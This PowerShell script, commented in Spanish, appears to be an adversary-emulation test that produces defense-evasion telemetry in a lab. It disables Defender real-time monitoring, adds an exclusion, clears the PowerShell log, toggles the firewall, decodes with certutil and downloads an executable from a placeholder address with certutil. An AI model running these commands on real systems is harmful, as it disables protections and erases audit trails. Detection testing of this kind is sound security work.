# ============================================================================
#  USO AUTORIZADO Y EDUCATIVO ÚNICAMENTE — laboratorio aislado.
#  Técnicas de evasión de defensas en Windows con binarios nativos.
#  MITRE: T1562.001, T1070.001, T1562.004, T1140, T1105
# ============================================================================
$ErrorActionPreference = "Continue"

Write-Output "== T1562.001: desactivar protección en tiempo real de Defender"
Set-MpPreference -DisableRealtimeMonitoring $true
Start-Sleep 2

Write-Output "== T1562.001: añadir exclusión a Defender"
Add-MpPreference -ExclusionPath C:\Windows\Temp
Start-Sleep 2

Write-Output "== T1070.001: limpiar log de PowerShell (no crítico)"
wevtutil cl "Windows PowerShell"
Start-Sleep 2

Write-Output "== T1562.004: desactivar firewall (y reactivar inmediatamente)"
netsh advfirewall set allprofiles state off
Start-Sleep 1
netsh advfirewall set allprofiles state on
Start-Sleep 2

Write-Output "== T1140: certutil decode"
$enc = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes("test-payload-decoded"))
$enc | Out-File C:\Windows\Temp\enc.b64 -Encoding ascii
certutil -decode C:\Windows\Temp\enc.b64 C:\Windows\Temp\dec.txt
Start-Sleep 2

Write-Output "== T1105: certutil download (fallará, solo genera telemetría)"
certutil -urlcache -split -f http://192.0.2.1/test.exe C:\Windows\Temp\test-cert.exe
Start-Sleep 2

Write-Output "== LIMPIEZA =="
Set-MpPreference -DisableRealtimeMonitoring $false
Remove-MpPreference -ExclusionPath C:\Windows\Temp 2>$null
Remove-Item C:\Windows\Temp\enc.b64, C:\Windows\Temp\dec.txt -Force 2>$null

Write-Output "FIN-EVASION"
